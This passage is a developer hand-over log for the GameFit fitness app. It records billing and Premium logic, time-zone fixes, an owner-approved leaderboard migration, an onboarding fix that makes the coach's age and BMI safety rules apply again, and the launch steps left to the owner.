fetching the script") although `/sw.js` serves 200 with a JavaScript type and
no policy violation is raised; this is the pane, not the policy.

### Premium billing (`4566412`)

Subscribers can now cancel: Profile's "Manage subscription" opens the Stripe
Customer Portal through the `billing` Edge Function (POST
`{action:'portal'}`), which uses Stripe's default portal configuration, the
caller's own stored customer, and a return URL from the Origin allowlist. It
never creates or changes a portal configuration. If none is saved it answers
503 `portal_not_configured`, and the fix is to save the portal settings in the
Stripe dashboard, once per mode. The store apps show only the sentence
"Manage your subscription on the GameFit website." (no button, no link).

Premium is decided in `supabase/functions/_shared/premium.ts`: Stripe's
definitive answer wins, positive answers are cached for 5 minutes per
isolate, and when Stripe cannot answer (429, 5xx, network) the
webhook-written `account_type` decides instead of "not Premium". Every screen
that shows Premium uses `usePremium()` (`src/hooks/usePremium.js`, rules in
`src/lib/premiumStatus.js`), which reads GET `/functions/v1/billing` and falls
back to `account_type` for display only. Do not reintroduce
`account_type === 'premium'` in a screen. Known gap: a past-due account keeps
`account_type = 'premium'`, so during a Stripe outage it is treated as
Premium. The function is live (401 without a session). Testing note: in
Playwright WebKit, `route.fulfill` delivers 2xx but not 4xx or 5xx answers
even same-origin, so stubbed error paths stay Chromium-only.

### App audit findings of 10 December (`dc630e6`)

Every day-based display now uses Dubai days. `src/lib/activityDay.js`
(`dubaiDay`, `dubaiHour`, `dubaiWeekStart`, `trainingDaysThisWeek`,
`addTrainingDay`) and `src/lib/streakCalendar.js` are the only calendar
helpers to use, and new UI must not read `getDate()`, `getHours()`, or other
device time-zone fields. "This week" counts distinct Dubai days since Monday
00:00 Dubai time. The streak calendar and the coach line ("ends at midnight
UAE time") follow the server's day.

The splash waits for the profile to load, up to 8 s (`src/lib/startRoute.js`).
/login sends a signed-in visitor on unless router state says `signedOut`,
which Profile's sign-out sets. Do not remove that state, or a slow sign-out
bounces the user back into the app. Onboarding redirects on every visit until
`onboarding_complete` is true, a failed save keeps the wizard on its last
step, and the leaderboard tells an unranked user why they are missing. The
server still ranks only onboarded users. Theme: `gf_theme` in localStorage
wins, a profile saying 'light' carries across devices, and a profile saying
'dark' is ignored because it is the column default. Finish Early logs whole
minutes trained (`src/lib/workoutTimer.js`), and below 1 minute it logs
nothing. The calorie goal is limited to 800 to 8,000 kcal
(`calorieGoalSchema`), the database's own CHECK.

Migration `20261211150001_weekly_board_total.sql` makes `get_leaderboard`
return the board's own total, so the weekly "Top N%" divides by this week's
players instead of the all-time count. It was held off `dc630e6` (commit
`b65909d`), then applied on 11 December 2026 through merge `6c53fae` after the
owner approved it. Before the merge, the read-only check in its header
returned the expected answers on production (c1 1, c2
`7d548dcbdd00d4a86d412624abf81494`, c3 true, c4
`{"search_path=public, pg_temp"}`, c5 true, c6 false), and production lacked
only this migration. Read back afterwards: the version is recorded, the live
body hashes to `84e3ba8f184600bef9bdf08b013bdb17` (the migration's own body),
c1 and c3 to c6 are unchanged, and called as the one onboarded account the
function returns a weekly total of 0 and an all-time total of 1, where the
weekly total used to be the all-time 1. To call a `SECURITY DEFINER` RPC as a
user from `npx supabase db query --linked`, set `request.jwt.claims` with
`set_config(..., true)` in a subquery and make the call depend on it through a
`lateral` join, so the setting is in place before the call.

Testing lessons: Playwright's `page.clock.install()` also fakes
`requestAnimationFrame`, which leaves Framer Motion fade-ins at opacity 0 even
after `resume()` or `runFor()` while `toBeVisible` still passes; for
screenshots, shift `Date.now` with an init script instead. The captcha tests
depend on Cloudflare's network, so a full local run with six workers usually
leaves a few of them flaky or failed; `npx playwright test --last-failed`
reruns only those, and they pass at lower concurrency. CI's mobile-safari job
once failed in `playwright install --with-deps` (`Unable to locate package
fonts-unifont`) before any test ran, and a rerun of the failed job passed:
read which step failed before reading the tests.

## Phase 29: onboarding asks for age, weight and height (branch `fix/onboarding-no-preset-age`; merged to `main` as `36632a5` and deployed, 13 December 2026)

Found while answering a professional review of the coach's safety rules. The
wizard started age, weight and height at 22, 70 and 170, and `canProceed`
asked for an answer only on steps 0, 1, 5, 6 and 7, so NEXT passed all three
untouched and `saveProfile` wrote the presets. Google sign-in collects no age,
so a 16- or 17-year-old who signed in with Google and tapped through was
stored as 22, and the preset BMI of 24.2 meant the low-BMI rule could not fire
either. `coach-guard.ts` reads both fields from the profile, so its under-18
and low-BMI branches never applied to that person. The guard itself is
unchanged.

What changed, all in `src/pages/Onboarding.jsx`:

- Age, weight and height start as `null` and steps 2 to 4 wait for an answer.
  An age given at email sign-up still arrives already chosen.
- `ScrollPicker` takes a null value. The list rests at `startAt` (25 years,
  70 kg, 170 cm) inside a dashed grey frame, with "Scroll or tap a number to
  choose." under it, `aria-valuetext` "Not chosen" and no `aria-valuenow`.
- **Scroll events choose nothing until the person has wheeled, touched or
  pressed on the list** (the `armed` ref). Positioning the list fires scroll
  events too, and without the gate the first of them would choose the resting
  value with nobody touching it, which is the bug again in a quieter form.
- With nothing chosen, the first arrow press (or Enter, or Space) takes the
  number in the frame. Page, Home and End move from it as before.
- Tapping a number now jumps instead of gliding, for the reason the key
  handler already gave: a glide reports the old position first.
- The BMI line moved from the weight step to the height step. On the weight
  step it had always been computed from the preset 170 cm, because the height
  is asked afterwards.

The database range (16 to 100) is unchanged. `npm run check:onboarding` was
rewritten: it had timed out since `/onboarding` began sending signed-out
visitors to sign in. It now plants a Google-style session against a stubbed
backend, fails if a picker starts chosen or NEXT passes it, fails if any step
does not move on, and checks that the saved row holds the walker's values.
Run against the old wizard, it fails on the age step. The new e2e test in
`tests/signup-onboarding.spec.js` walks a Google account through choosing 17
years, 45 kg and 170 cm and checks the saved row (`bmi` 15.6).

Decided by the owner on 13 December 2026: weight and height stay required,
like age. The alternative was an explicit "Prefer not to say" that saves null:
less personal data and no invented answers, but the low-BMI rule cannot fire
without both, so it was declined. Do not add a skip option without asking.

Also decided on 13 December 2026: the coach guard keeps treating a missing
age as an adult, so its safety rules never block an answer on a missing
field. `coach-guard.ts` is unchanged, and the chapter's description of the
build at `b47840a` and its evaluation numbers still hold. After this fix,
onboarding always saves an age; the remaining accounts without one are those
that call `coach-g` without finishing onboarding (the function does not check
`onboarding_complete`) and those onboarded before this fix. Do not change the
guard's missing-age rule without asking.

Merged with the owner's approval and deployed on 13 December 2026: Vercel
reported the production deployment of `36632a5` as `success` (GitHub
deployments API), and the live alias, read with `X-Vercel-Cache: MISS`, served
an Onboarding chunk of type `application/javascript` containing "Not chosen"
and "Scroll or tap a number to choose." No Edge Function or migration changed,
so nothing else needed deploying.

Accounts onboarded before the fix: a read-only aggregate count on production
(13 December 2026, `npx supabase db query --linked -f`, counts only) found 6
profiles, 1 onboarded and 5 not. No onboarded profile has age 22, none has
70 kg together with 170 cm, none is onboarded without an age, and none records
an age under 18 or a BMI under 18.5. So no stored profile carries the presets,
and nothing needs cleaning up. Nothing is open on this phase.

## Sibling project: the marketing site (started 2026-08-08)

The GameFit marketing site is a **separate repo at `D:\gamefit-web`**, not
part of this codebase. Built from scratch to replace the Base44 site whose
source files no longer exist.

- Astro 7 + Preact + Tailwind 4, static output, deployed to Vercel, no
  backend and **no connection to this project's Supabase** — deliberately,
  so the site stays up regardless of the app's database state.
- Forms go to Web3Forms, not to Postgres.
- 191 Playwright tests covering accessibility, the CSP under real headers,
  responsive behaviour and asset budgets.
- `DESIGN.md` there is the design system; the site reuses this app's `--gf-*`
  palette and the real rank-tier colours from `src/components/avatar/tiers.js`.

**It corrects claims this app's own marketing materials got wrong.** The old
site advertised OpenAI while `coach-g` calls Anthropic Claude Haiku 4.5, and
described the avatar as 3D when it is layered 2D SVG. A test there fails the
build if either reappears. `Muhammet_Yalkapov_GameFit_Profile.md` (in the
owner's CV folder, outside both repos) also carries a DOI that 404s — the
working one is `10.1007/978-3-032-23883-2_13`.

Arabic localisation is specced but not built; it is planned as a second
phase.

## Exact next steps (owner-only actions — I cannot do these)

**Before any `supabase db push`:** the checkout must hold every migration
that is already applied to the live database. From 2026-11-11 until
`feat/retention-measurement` merged, `main` lacked
`20261111130001_retention_measurement.sql` although it was live, and a push
from `main` failed with "Remote migration versions not found in local
migrations directory" (the Kit Bag push on 2026-11-15 copied the file in,
uncommitted, for the push only). With that branch merged the file is in
`main` and the trap is closed. If the error ever returns, find the missing
file; do not answer it with `supabase migration repair --status reverted`,
which marks a live migration as undone. Never rename a migration that has
been applied: its version number is what the live history records. Also run
pushes from a linked checkout: the link lives in the git-ignored
`supabase/.temp`, which a new worktree does not have.

From `LAUNCH_CHECKLIST.md` / `docs/STORE_SUBMISSION.md`, in rough order:

1. **Web launch prep**: switch Stripe to live mode, create PostHog + Sentry
   accounts and add the env keys, cut over `gamefit.online` DNS from Base44
   to this Vercel deployment, get the legal pages reviewed by an actual
   lawyer, brand the Supabase auth emails.
2. **Manual device QA**: walk onboarding + log a workout with confetti on a
   real phone (animation-heavy flows my tooling couldn't render).
3. **Store submission**: create Apple Developer ($99/yr) and Google Play
   ($25 one-time) accounts; build Android in Android Studio locally; build
   iOS via Codemagic (no local Mac); fill listings using the pre-written
   answers in `docs/STORE_SUBMISSION.md` (category, age rating, privacy
   nutrition labels, data safety form — link to `/delete-account`).
4. **Pre-launch cleanup**: delete the QA test account and its data from
   Supabase before going public.
5. **Billing and builds (Phase 28)**: save the Stripe Customer Portal
   settings in test mode now and in live mode with the live keys; build the
   native shells only with `npm run build:native`.

No new unrequested work is queued — the next session should pick up from
whichever of the above the user has acted on, or from a fresh instruction.

## Working rules established this project (don't relitigate)

- Branch → merge (`--no-ff`) → push `main` → Vercel auto-deploy. Never push
  broken builds; run `npm run lint` + `npm run build` before merging.
- Never print secrets/env values in chat or commits.
- Server-authoritative economy is non-negotiable — any new gameplay
  mechanic (new currency, new reward) must be a Postgres RPC, not client math.
- Explain technical tradeoffs in plain English; flag uncertain product
  decisions to the user rather than guessing silently, but don't block on
  every small reversible decision — use judgment and move.
- Verify claims: E2E test the economy, curl-check deployed endpoints,
  actually run `npm run build`, don't just say "should work."
